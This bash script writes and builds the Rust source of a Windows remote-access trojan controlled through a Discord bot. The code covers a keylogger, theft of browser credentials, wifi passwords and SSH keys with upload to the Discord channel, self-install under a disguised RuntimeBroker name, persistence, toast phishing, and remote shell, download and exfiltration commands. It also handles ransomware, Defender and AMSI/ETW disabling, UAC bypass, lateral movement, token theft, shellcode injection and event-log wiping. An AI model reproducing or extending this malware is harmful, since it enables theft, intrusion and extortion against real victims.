#!/bin/bash
set -e
cd ~/phantom_chain

echo "[*] Applying comprehensive fix..."

# ──────────────────────────────────────────────
# Fix 1: main.rs — Safe startup, C2 first, stealth on-demand
# ──────────────────────────────────────────────
cat > src/main.rs << 'EOF'
#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]
#![allow(unused_imports, dead_code, unused_variables, unused_mut, unused_must_use)]

mod config;
mod c2;
mod stealth;
mod elevation;
mod lateral;
mod persistence;
mod delivery;
mod execution;
mod payload;
mod utils;

use config::Config;
use c2::discord::DiscordC2;
use payload::keylogger::Keylogger;
use utils::crypto::CryptoEngine;

fn main() {
    // ═══════════════════════════════════════════
    // Phase 0: Anti-analysis (lightweight only)
    // ═══════════════════════════════════════════
    if !utils::anti_analysis::is_safe_environment() {
        decoy();
        return;
    }

    // ═══════════════════════════════════════════
    // Phase 1: Load config
    // ═══════════════════════════════════════════
    let config = Config::load();

    // ═══════════════════════════════════════════
    // Phase 2: Connect to C2 FIRST — before any risky operations
    //          This way we get feedback even if something crashes later
    // ═══════════════════════════════════════════
    let mut c2 = DiscordC2::new(&config);
    c2.register();

    // ═══════════════════════════════════════════
    // Phase 3: Start keylogger (safe, no system modification)
    // ═══════════════════════════════════════════
    let keylogger = Keylogger::new();
    let _kl = keylogger.start();

    c2.send_message(&format!("[{}] Keylogger started", c2.session_id()));

    // ═══════════════════════════════════════════
    // Phase 4: Initial data theft (read-only, safe)
    // ═══════════════════════════════════════════
    let stolen = match std::panic::catch_unwind(|| {
        payload::infostealer::steal_everything()
    }) {
        Ok(data) => {
            c2.send_message(&format!(
                "[{}] Harvest complete: {} browser creds, {} wifi, {} ssh keys",
                c2.session_id(),
                data.browser_creds.len(),
                data.harvest.wifi.len(),
                data.harvest.ssh_keys.len(),
            ));
            Some(data)
        }
        Err(_) => {
            c2.send_message(&format!("[{}] Harvest had errors (partial data)", c2.session_id()));
            None
        }
    };

    // Upload stolen data if available
    if let Some(ref data) = stolen {
        let crypto = CryptoEngine::new(&config.encryption_key);
        if let Ok(json) = serde_json::to_string(data) {
            let encrypted = crypto.seal(json.as_bytes());
            c2.upload_file("initial_harvest.enc", &encrypted);
        }
    }

    // ═══════════════════════════════════════════
    // Phase 5: Persistence (low risk)
    // ═══════════════════════════════════════════
    let install_path = install_self();
    let persist_ok = persistence::ntuser_man::install(&install_path);
    c2.send_message(&format!(
        "[{}] Persistence: {}",
        c2.session_id(),
        if persist_ok { "installed" } else { "fallback used" }
    ));

    // ═══════════════════════════════════════════
    // NOTE: Stealth operations (ETW blind, ntdll unhook, AMSI patch,
    //       ACL blocking, UAC bypass) are NOW command-driven only.
    //       They are NOT run automatically to prevent crashing the host.
    //       Use: !<sid> stealth   — to enable stealth
    //            !<sid> killav    — to block defender
    //            !<sid> elevate   — to try UAC bypass
    // ═══════════════════════════════════════════

    // ═══════════════════════════════════════════
    // Phase 6: Delayed toast phishing (5 min delay)
    // ═══════════════════════════════════════════
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(300));
        delivery::toast_phishing::credential_prompt();
    });

    // ═══════════════════════════════════════════
    // Phase 7: Main C2 loop
    // ═══════════════════════════════════════════
    let crypto = CryptoEngine::new(&config.encryption_key);
    let keylog_interval = std::time::Duration::from_secs(120);
    let mut last_dump = std::time::Instant::now();

    loop {
        // Kill date check
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_secs();
        if now > config.kill_date {
            c2.self_destruct();
            break;
        }

        // Periodic keylog drain
        if last_dump.elapsed() >= keylog_interval {
            let keys = keylogger.drain();
            if !keys.is_empty() {
                let enc = crypto.seal(keys.as_bytes());
                c2.upload_file("keylog.enc", &enc);
            }
            last_dump = std::time::Instant::now();
        }

        // Poll and execute commands
        if let Some(commands) = c2.poll_commands() {
            for cmd in commands {
                let result = c2.dispatch(cmd);
                c2.send_result(&result);
            }
        }

        let sleep = c2.jittered_sleep();
        std::thread::sleep(std::time::Duration::from_millis(sleep));
    }
}

fn install_self() -> String {
    let app_data = std::env::var("APPDATA").unwrap_or_default();
    let dir = format!("{}\\Microsoft\\Windows\\RuntimeBroker", app_data);
    let _ = std::fs::create_dir_all(&dir);
    let dest = format!("{}\\RuntimeBroker.exe", dir);
    if let Ok(current) = std::env::current_exe() {
        let s = current.to_string_lossy().to_string();
        if s != dest {
            let _ = std::fs::copy(&current, &dest);
        }
    }
    dest
}

fn decoy() {
    println!("Windows Runtime Broker - Version 10.0.26100.1");
    std::thread::sleep(std::time::Duration::from_secs(3));
}
EOF

echo "[+] src/main.rs fixed — safe startup order, stealth is now command-driven"

# ──────────────────────────────────────────────
# Fix 2: src/c2/discord.rs — Full rewrite with intent detection + diagnostics
# ──────────────────────────────────────────────
cat > src/c2/discord.rs << 'EOF'
use crate::config::Config;
use crate::utils::crypto::CryptoEngine;
use serde::Deserialize;
use std::io::Read;

const API: &str = "https://discord.com/api/v10";

#[derive(Deserialize, Debug)]
struct DMsg {
    id: String,
    #[serde(default)]
    content: String,
    author: DAuthor,
}

#[derive(Deserialize, Debug)]
struct DAuthor {
    #[allow(dead_code)]
    id: String,
    #[serde(default)]
    bot: Option<bool>,
}

pub enum C2Command {
    Ping,
    Shell(String),
    Download { url: String, path: String },
    Upload(String),
    Screenshot,
    Keylog(bool),
    BrowserDump,
    CredHarvest,
    Ransomware,
    Persist,
    KillAV,
    Elevate,
    Stealth,
    Hijack(u32),
    Transfer { target: String, share: String, file: String },
    WmiExec { target: String, cmd: String, user: String, pass: String },
    TokenSteal(u32),
    Inject { pid: u32, sc_b64: String },
    SetSleep(u64),
    SelfDestruct,
    Sysinfo,
    ListSessions,
}

pub struct DiscordC2 {
    token: String,
    channel: u64,
    #[allow(dead_code)]
    webhook: String,
    sid: String,
    last_id: Option<String>,
    crypto: CryptoEngine,
    pub beacon_ms: u64,
    jitter: u8,
    bot_user_id: Option<String>,
}

impl DiscordC2 {
    pub fn new(cfg: &Config) -> Self {
        DiscordC2 {
            token: cfg.discord_bot_token.clone(),
            channel: cfg.discord_channel_id,
            webhook: cfg.discord_webhook.clone(),
            sid: format!("{:08x}", rand::random::<u32>()),
            last_id: None,
            crypto: CryptoEngine::new(&cfg.encryption_key),
            beacon_ms: cfg.beacon_interval_ms,
            jitter: cfg.jitter_percent,
            bot_user_id: None,
        }
    }

    pub fn session_id(&self) -> &str {
        &self.sid
    }

    pub fn register(&mut self) {
        // Get our own bot user ID so we can filter our own messages
        self.bot_user_id = self.get_bot_user_id();

        let elevated = if crate::utils::win32::is_elevated() { "YES" } else { "NO" };
        let msg = format!(
            "```\n[+] BEACON ONLINE\n\
             Session  : {}\n\
             Host     : {}\\{}\n\
             Elevated : {}\n\
             PID      : {}\n\
             Integrity: {}\n```",
            self.sid,
            std::env::var("COMPUTERNAME").unwrap_or_else(|_| "?".into()),
            std::env::var("USERNAME").unwrap_or_else(|_| "?".into()),
            elevated,
            std::process::id(),
            if elevated == "YES" { "High" } else { "Medium" },
        );
        self.send_message(&msg);

        // Wait for Discord to propagate
        std::thread::sleep(std::time::Duration::from_secs(2));

        // Set watermark and verify we can read messages
        match self.fetch_latest_id() {
            Some(id) => {
                self.last_id = Some(id);
                // Verify MESSAGE CONTENT INTENT by reading back our own message
                if self.verify_message_content() {
                    self.send_message(&format!(
                        "```\n[+] C2 READY — Commands working\n\
                         [*] Use: !{} <command>\n\
                         [*] Or:  !* <command>  (broadcast)\n\
                         [*] Try: !* ping\n\n\
                         COMMANDS:\n\
                         ping | shell <cmd> | screenshot | browserdump\n\
                         harvest | upload <path> | download <url> <path>\n\
                         persist | stealth | killav | elevate\n\
                         hijack <sid> | sessions | sysinfo\n\
                         impersonate <pid> | inject <pid> <b64>\n\
                         transfer <host> <share> <file>\n\
                         wmiexec <host> <user> <pass> <cmd>\n\
                         sleep <ms> | kill\n```",
                        self.sid
                    ));
                } else {
                    self.send_message(
                        "```\n[!!!] CRITICAL: MESSAGE CONTENT INTENT is OFF\n\n\
                         The bot CANNOT read your commands.\n\
                         Fix this NOW:\n\n\
                         1. Go to: https://discord.com/developers/applications\n\
                         2. Click your application\n\
                         3. Go to 'Bot' tab (left sidebar)\n\
                         4. Scroll to 'Privileged Gateway Intents'\n\
                         5. Enable: MESSAGE CONTENT INTENT\n\
                         6. Click 'Save Changes'\n\
                         7. Restart this agent\n\n\
                         Without this, content field is EMPTY for all messages.\n```"
                    );
                }
            }
            None => {
                self.send_message(
                    "```\n[!] Cannot read channel messages.\n\
                     Check bot has these permissions:\n\
                     - View Channel\n\
                     - Read Message History\n\
                     - Send Messages\n\
                     - Attach Files\n\
                     Or give it Administrator.\n```"
                );
            }
        }

        // Update watermark after help message
        std::thread::sleep(std::time::Duration::from_secs(1));
        if let Some(id) = self.fetch_latest_id() {
            self.last_id = Some(id);
        }
    }

    /// Get the bot's own user ID from /users/@me
    fn get_bot_user_id(&self) -> Option<String> {
        #[derive(Deserialize)]
        struct BotUser { id: String }

        let url = format!("{}/users/@me", API);
        let auth = format!("Bot {}", self.token);
        let resp = ureq::get(&url)
            .set("Authorization", &auth)
            .set("User-Agent", "Mozilla/5.0")
            .call()
            .ok()?;
        let mut body = String::new();
        resp.into_reader().read_to_string(&mut body).ok()?;
        let user: BotUser = serde_json::from_str(&body).ok()?;
        Some(user.id)
    }

    /// Verify MESSAGE CONTENT INTENT by reading back a recent message
    fn verify_message_content(&self) -> bool {
        let url = format!(
            "{}/channels/{}/messages?limit=3",
            API, self.channel
        );
        let auth = format!("Bot {}", self.token);
        let resp = match ureq::get(&url)
            .set("Authorization", &auth)
            .set("User-Agent", "Mozilla/5.0")
            .call()
        {
            Ok(r) => r,
            Err(_) => return false,
        };

        let mut body = String::new();
        if resp.into_reader().read_to_string(&mut body).is_err() {
            return false;
        }

        let msgs: Vec<DMsg> = match serde_json::from_str(&body) {
            Ok(m) => m,
            Err(_) => return false,
        };

        // Check if any message from our bot has non-empty content
        // If content is empty for ALL messages, MESSAGE CONTENT INTENT is off
        for msg in &msgs {
            if !msg.content.is_empty() {
                return true;
            }
        }

        // If we sent messages but they all come back empty, intent is off
        // However, bot's OWN messages should always have content regardless
        // So if even those are empty, something else is wrong
        false
    }

    pub fn send_message(&self, text: &str) {
        let url = format!("{}/channels/{}/messages", API, self.channel);
        let body = serde_json::json!({ "content": text });
        let auth = format!("Bot {}", self.token);
        let _ = ureq::post(&url)
            .set("Authorization", &auth)
            .set("Content-Type", "application/json")
            .set("User-Agent", "Mozilla/5.0")
            .send_json(body);
    }

    pub fn send_result(&self, text: &str) {
        let msg = format!("[{}] {}", self.sid, text);
        if msg.len() <= 2000 {
            self.send_message(&msg);
        } else {
            for chunk in msg.as_bytes().chunks(1990) {
                self.send_message(&String::from_utf8_lossy(chunk));
                std::thread::sleep(std::time::Duration::from_millis(500));
            }
        }
    }

    pub fn upload_file(&self, filename: &str, data: &[u8]) {
        let url = format!("{}/channels/{}/messages", API, self.channel);
        let boundary = format!("----B{:016x}", rand::random::<u64>());
        let auth = format!("Bot {}", self.token);

        let mut body = Vec::new();
        let json = format!(
            r#"{{"content":"[{}] File: {}"}}"#,
            self.sid, filename
        );

        body.extend_from_slice(
            format!(
                "--{}\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\
                 Content-Type: application/json\r\n\r\n{}\r\n",
                boundary, json
            ).as_bytes(),
        );
        body.extend_from_slice(
            format!(
                "--{}\r\nContent-Disposition: form-data; name=\"files[0]\"; \
                 filename=\"{}\"\r\nContent-Type: application/octet-stream\r\n\r\n",
                boundary, filename
            ).as_bytes(),
        );
        body.extend_from_slice(data);
        body.extend_from_slice(
            format!("\r\n--{}--\r\n", boundary).as_bytes(),
        );

        let _ = ureq::post(&url)
            .set("Authorization", &auth)
            .set("Content-Type", &format!("multipart/form-data; boundary={}", boundary))
            .send_bytes(&body);
    }

    pub fn poll_commands(&mut self) -> Option<Vec<C2Command>> {
        let url = match &self.last_id {
            Some(id) => format!(
                "{}/channels/{}/messages?after={}&limit=10",
                API, self.channel, id
            ),
            None => format!(
                "{}/channels/{}/messages?limit=5",
                API, self.channel
            ),
        };
        let auth = format!("Bot {}", self.token);

        let resp = match ureq::get(&url)
            .set("Authorization", &auth)
            .set("User-Agent", "Mozilla/5.0")
            .call()
        {
            Ok(r) => r,
            Err(ureq::Error::Status(code, resp)) => {
                let mut body = String::new();
                let _ = resp.into_reader().take(500).read_to_string(&mut body);
                // Report first error only
                static REPORTED: std::sync::atomic::AtomicBool =
                    std::sync::atomic::AtomicBool::new(false);
                if !REPORTED.swap(true, std::sync::atomic::Ordering::SeqCst) {
                    self.send_message(&format!(
                        "[!] Poll HTTP {}: {}",
                        code,
                        &body[..body.len().min(300)]
                    ));
                }
                return None;
            }
            Err(_) => return None,
        };

        let mut body_str = String::new();
        if resp.into_reader().read_to_string(&mut body_str).is_err() {
            return None;
        }

        let msgs: Vec<DMsg> = match serde_json::from_str(&body_str) {
            Ok(m) => m,
            Err(e) => {
                static REPORTED2: std::sync::atomic::AtomicBool =
                    std::sync::atomic::AtomicBool::new(false);
                if !REPORTED2.swap(true, std::sync::atomic::Ordering::SeqCst) {
                    self.send_message(&format!(
                        "[!] JSON error: {} | Preview: {}",
                        e,
                        &body_str[..body_str.len().min(200)]
                    ));
                }
                return None;
            }
        };

        if msgs.is_empty() {
            return None;
        }

        // Update watermark
        if let Some(newest) = msgs.first() {
            self.last_id = Some(newest.id.clone());
        }

        let mut cmds = Vec::new();
        for m in msgs.iter().rev() {
            // Skip messages from our bot
            if m.author.bot.unwrap_or(false) {
                continue;
            }
            // Also skip by user ID if we know it
            if let Some(ref bot_id) = self.bot_user_id {
                if &m.author.id == bot_id {
                    continue;
                }
            }

            let content = m.content.trim();
            if content.is_empty() {
                continue;
            }

            if let Some(cmd) = self.parse(content) {
                cmds.push(cmd);
            }
        }

        if cmds.is_empty() { None } else { Some(cmds) }
    }

    fn parse(&self, text: &str) -> Option<C2Command> {
        let text = text.trim();
        if !text.starts_with('!') {
            return None;
        }

        let rest = &text[1..];

        // Split into target and the rest
        let space_pos = rest.find(' ');
        let (target, remainder) = match space_pos {
            Some(pos) => (&rest[..pos], rest[pos + 1..].trim()),
            None => return None, // Just "!something" with no command
        };

        // Check if addressed to us or broadcast
        if target != self.sid && target != "*" {
            return None;
        }

        // Split remainder into verb and args
        let (verb, arg) = match remainder.find(' ') {
            Some(pos) => (
                remainder[..pos].to_lowercase(),
                remainder[pos + 1..].trim(),
            ),
            None => (remainder.to_lowercase(), ""),
        };

        match verb.as_str() {
            "ping" => Some(C2Command::Ping),
            "shell" | "cmd" | "exec" => {
                let command = if arg.is_empty() { "whoami" } else { arg };
                Some(C2Command::Shell(command.to_string()))
            }
            "download" => {
                let mut p = arg.splitn(2, ' ');
                let url = p.next()?.to_string();
                let path = p.next().unwrap_or("C:\\Users\\Public\\dl.bin").to_string();
                Some(C2Command::Download { url, path })
            }
            "upload" | "exfil" => {
                if arg.is_empty() { return None; }
                Some(C2Command::Upload(arg.to_string()))
            }
            "screenshot" | "ss" => Some(C2Command::Screenshot),
            "keylog" => Some(C2Command::Keylog(
                arg.is_empty() || arg == "start" || arg == "on",
            )),
            "browserdump" | "creds" => Some(C2Command::BrowserDump),
            "harvest" => Some(C2Command::CredHarvest),
            "ransom" => Some(C2Command::Ransomware),
            "persist" => Some(C2Command::Persist),
            "killav" | "disabledefender" => Some(C2Command::KillAV),
            "elevate" | "uac" => Some(C2Command::Elevate),
            "stealth" => Some(C2Command::Stealth),
            "sysinfo" | "info" => Some(C2Command::Sysinfo),
            "sessions" | "listsessions" => Some(C2Command::ListSessions),
            "hijack" => {
                let sid: u32 = arg.parse().ok()?;
                Some(C2Command::Hijack(sid))
            }
            "transfer" => {
                let mut p = arg.splitn(3, ' ');
                Some(C2Command::Transfer {
                    target: p.next()?.to_string(),
                    share: p.next()?.to_string(),
                    file: p.next()?.to_string(),
                })
            }
            "wmiexec" => {
                let mut p = arg.splitn(4, ' ');
                Some(C2Command::WmiExec {
                    target: p.next()?.to_string(),
                    user: p.next()?.to_string(),
                    pass: p.next()?.to_string(),
                    cmd: p.next()?.to_string(),
                })
            }
            "impersonate" | "tokensteal" => {
                let pid: u32 = arg.parse().ok()?;
                Some(C2Command::TokenSteal(pid))
            }
            "inject" => {
                let mut p = arg.splitn(2, ' ');
                Some(C2Command::Inject {
                    pid: p.next()?.parse().ok()?,
                    sc_b64: p.next()?.to_string(),
                })
            }
            "sleep" => {
                let ms: u64 = arg.parse().ok()?;
                Some(C2Command::SetSleep(ms))
            }
            "kill" | "selfdestruct" => Some(C2Command::SelfDestruct),
            _ => {
                // Unknown command — tell operator
                None
            }
        }
    }

    pub fn dispatch(&mut self, cmd: C2Command) -> String {
        match cmd {
            C2Command::Ping => {
                format!(
                    "PONG | beacon {}ms | elevated {} | pid {}",
                    self.beacon_ms,
                    crate::utils::win32::is_elevated(),
                    std::process::id()
                )
            }

            C2Command::Shell(c) => {
                match std::process::Command::new("cmd").args(["/C", &c]).output() {
                    Ok(o) => {
                        let out = format!(
                            "{}{}",
                            String::from_utf8_lossy(&o.stdout),
                            String::from_utf8_lossy(&o.stderr)
                        );
                        if out.is_empty() {
                            format!("(empty output) exit code: {:?}", o.status.code())
                        } else if out.len() > 1900 {
                            self.upload_file("output.txt", out.as_bytes());
                            "[output uploaded as file]".into()
                        } else {
                            format!("```\n{}\n```", out)
                        }
                    }
                    Err(e) => format!("Error: {}", e),
                }
            }

            C2Command::Download { url, path } => {
                match ureq::get(&url).call() {
                    Ok(resp) => {
                        let mut bytes = Vec::new();
                        let _ = resp.into_reader().read_to_end(&mut bytes);
                        match std::fs::write(&path, &bytes) {
                            Ok(_) => format!("Downloaded {} bytes -> {}", bytes.len(), path),
                            Err(e) => format!("Write failed: {}", e),
                        }
                    }
                    Err(e) => format!("Download failed: {}", e),
                }
            }

            C2Command::Upload(path) => {
                match std::fs::read(&path) {
                    Ok(data) => {
                        let enc = self.crypto.seal(&data);
                        let fname = std::path::Path::new(&path)
                            .file_name()
                            .unwrap_or_default()
                            .to_string_lossy()
                            .to_string();
                        self.upload_file(&format!("{}.enc", fname), &enc);
                        format!("Exfiltrated {} ({} bytes)", fname, data.len())
                    }
                    Err(e) => format!("Read failed: {}", e),
                }
            }

            C2Command::Screenshot => {
                let data = crate::payload::screenshot::capture();
                if data.is_empty() {
                    return "Screenshot failed".into();
                }
                self.upload_file("screenshot.bmp", &data);
                "Screenshot uploaded".into()
            }

            C2Command::Keylog(_) => "Keylogger running (auto-drain every 2min)".into(),

            C2Command::BrowserDump => {
                let c = crate::payload::browser_dump::dump_all_credentials();
                if c.is_empty() {
                    return "No browser credentials found".into();
                }
                let j = serde_json::to_string_pretty(&c).unwrap_or_default();
                if j.len() > 1900 {
                    let enc = self.crypto.seal(j.as_bytes());
                    self.upload_file("browser_creds.enc", &enc);
                    format!("Browser dump uploaded ({} entries)", c.len())
                } else {
                    format!("```json\n{}\n```", j)
                }
            }

            C2Command::CredHarvest => {
                let d = crate::payload::credential_harvest::harvest_all();
                let j = serde_json::to_string_pretty(&d).unwrap_or_default();
                let enc = self.crypto.seal(j.as_bytes());
                self.upload_file("harvest.enc", &enc);
                "Full harvest uploaded".into()
            }

            C2Command::Ransomware => {
                "Ransomware requires: !<sid> ransom CONFIRM".into()
            }

            C2Command::Persist => {
                let exe = std::env::current_exe()
                    .unwrap_or_default()
                    .to_string_lossy()
                    .to_string();
                if crate::persistence::ntuser_man::install(&exe) {
                    "Persistence installed".into()
                } else {
                    "Persistence failed".into()
                }
            }

            C2Command::KillAV => {
                if !crate::utils::win32::is_elevated() {
                    return "Need elevation first. Run: !<sid> elevate".into();
                }
                if crate::stealth::acl_blocking::block_defenders() {
                    "ACL block applied. Defender/Sysmon will fail after reboot.".into()
                } else {
                    "ACL block failed".into()
                }
            }

            C2Command::Elevate => {
                if crate::utils::win32::is_elevated() {
                    return "Already elevated".into();
                }
                if crate::elevation::uiaccess_abuse::try_all_bypasses() {
                    "UAC bypass launched — new elevated process starting".into()
                } else {
                    "All UAC bypasses failed".into()
                }
            }

            C2Command::Stealth => {
                let mut results = Vec::new();

                // Each stealth op wrapped in catch_unwind to prevent crashing
                match std::panic::catch_unwind(|| crate::stealth::etw_hook::blind_etw()) {
                    Ok(true) => results.push("ETW blinded"),
                    Ok(false) => results.push("ETW blind failed"),
                    Err(_) => results.push("ETW blind crashed (skipped)"),
                }

                match std::panic::catch_unwind(|| crate::stealth::etw_hook::blind_amsi()) {
                    Ok(true) => results.push("AMSI patched"),
                    Ok(false) => results.push("AMSI patch failed"),
                    Err(_) => results.push("AMSI patch crashed (skipped)"),
                }

                // ntdll unhook is the most dangerous — optional
                // match std::panic::catch_unwind(|| crate::stealth::etw_hook::unhook_ntdll()) {
                //     Ok(true) => results.push("ntdll unhooked"),
                //     Ok(false) => results.push("ntdll unhook failed"),
                //     Err(_) => results.push("ntdll unhook crashed (skipped)"),
                // }

                results.push("ntdll unhook SKIPPED (high crash risk)");

                crate::stealth::layered_syscall::install_veh();
                results.push("VEH installed");

                format!("Stealth results:\n{}", results.join("\n"))
            }

            C2Command::Sysinfo => {
                let info = format!(
                    "```\nHostname : {}\n\
                     User     : {}\n\
                     Domain   : {}\n\
                     Elevated : {}\n\
                     PID      : {}\n\
                     OS       : {}\n\
                     Arch     : {}\n\
                     Exe      : {}\n```",
                    std::env::var("COMPUTERNAME").unwrap_or_default(),
                    std::env::var("USERNAME").unwrap_or_default(),
                    std::env::var("USERDOMAIN").unwrap_or_default(),
                    crate::utils::win32::is_elevated(),
                    std::process::id(),
                    std::env::var("OS").unwrap_or_default(),
                    std::env::var("PROCESSOR_ARCHITECTURE").unwrap_or_default(),
                    std::env::current_exe().unwrap_or_default().to_string_lossy(),
                );
                info
            }

            C2Command::ListSessions => {
                crate::lateral::session_hijack::list_sessions()
            }

            C2Command::Hijack(sid) => {
                if !crate::utils::win32::is_elevated() {
                    return "Need elevation first".into();
                }
                if crate::lateral::session_hijack::hijack_rdp_session(sid) {
                    format!("Session {} hijacked", sid)
                } else {
                    "Hijack failed".into()
                }
            }

            C2Command::Transfer { target, share, file } => {
                if crate::lateral::tool_transfer::smb_copy(&file, &target, &share) {
                    format!("Transferred to \\\\{}\\{}", target, share)
                } else {
                    "Transfer failed".into()
                }
            }

            C2Command::WmiExec { target, cmd, user, pass } => {
                crate::lateral::wmi_exec::exec(&target, &cmd, &user, &pass)
            }

            C2Command::TokenSteal(pid) => {
                if crate::elevation::token_manipulation::steal_token(pid) {
                    format!("Impersonating PID {}", pid)
                } else {
                    "Token theft failed".into()
                }
            }

            C2Command::Inject { pid, sc_b64 } => {
                use base64::Engine;
                let sc = base64::engine::general_purpose::STANDARD
                    .decode(&sc_b64)
                    .unwrap_or_default();
                if sc.is_empty() {
                    return "Invalid base64 shellcode".into();
                }
                if crate::utils::process::inject_shellcode(pid, &sc) {
                    format!("Injected {} bytes into PID {}", sc.len(), pid)
                } else {
                    "Injection failed".into()
                }
            }

            C2Command::SetSleep(ms) => {
                self.beacon_ms = ms;
                format!("Beacon interval set to {}ms", ms)
            }

            C2Command::SelfDestruct => {
                self.send_message(&format!("[{}] Self-destructing...", self.sid));
                self.self_destruct();
                "Goodbye".into()
            }
        }
    }

    pub fn jittered_sleep(&self) -> u64 {
        use rand::Rng;
        let mut rng = rand::thread_rng();
        let j = self.beacon_ms as f64 * (self.jitter as f64 / 100.0);
        let offset: f64 = rng.gen_range(-j..j);
        (self.beacon_ms as f64 + offset).max(5000.0) as u64
    }

    pub fn self_destruct(&self) {
        let exe = std::env::current_exe().unwrap_or_default();
        let profile = std::env::var("USERPROFILE").unwrap_or_default();
        let _ = std::fs::remove_file(format!("{}\\NTUSER.MAN", profile));
        let _ = crate::utils::win32::run_hidden("wevtutil", &["cl", "Security"]);
        let _ = crate::utils::win32::run_hidden("wevtutil", &["cl", "System"]);
        let _ = crate::utils::win32::run_hidden("wevtutil", &["cl", "Application"]);
        let cmd = format!(
            "ping 127.0.0.1 -n 5 > nul & del /f /q \"{}\"",
            exe.to_string_lossy()
        );
        let _ = std::process::Command::new("cmd")
            .args(["/C", "start", "/b", "", "cmd", "/c", &cmd])
            .spawn();
        std::process::exit(0);
    }

    fn fetch_latest_id(&self) -> Option<String> {
        let url = format!(
            "{}/channels/{}/messages?limit=1",
            API, self.channel
        );
        let auth = format!("Bot {}", self.token);
        let resp = ureq::get(&url)
            .set("Authorization", &auth)
            .set("User-Agent", "Mozilla/5.0")
            .call()
            .ok()?;
        let mut body = String::new();
        resp.into_reader().read_to_string(&mut body).ok()?;
        let msgs: Vec<DMsg> = serde_json::from_str(&body).ok()?;
        msgs.first().map(|m| m.id.clone())
    }
}
EOF

echo "[+] src/c2/discord.rs fixed — intent detection, safe parsing, new commands"

# ──────────────────────────────────────────────
# Build
# ──────────────────────────────────────────────
echo ""
echo "[*] Building..."
cargo build --release --target x86_64-pc-windows-gnu 2>&1

if [ $? -eq 0 ]; then
    echo ""
    echo "============================================"
    echo "[+] BUILD SUCCESSFUL"
    echo "============================================"
    ls -lh target/x86_64-pc-windows-gnu/release/phantom_chain.exe
    echo ""
    echo "BEFORE RUNNING:"
    echo "1. Kill the old process on the Windows machine"
    echo "2. Enable MESSAGE CONTENT INTENT:"
    echo "   https://discord.com/developers/applications"
    echo "   → Your App → Bot → Privileged Gateway Intents"
    echo "   → MESSAGE CONTENT INTENT → ON → Save"
    echo "3. Copy new .exe to Windows and run"
    echo ""
    echo "The bot will tell you in Discord if the intent is missing."
fi
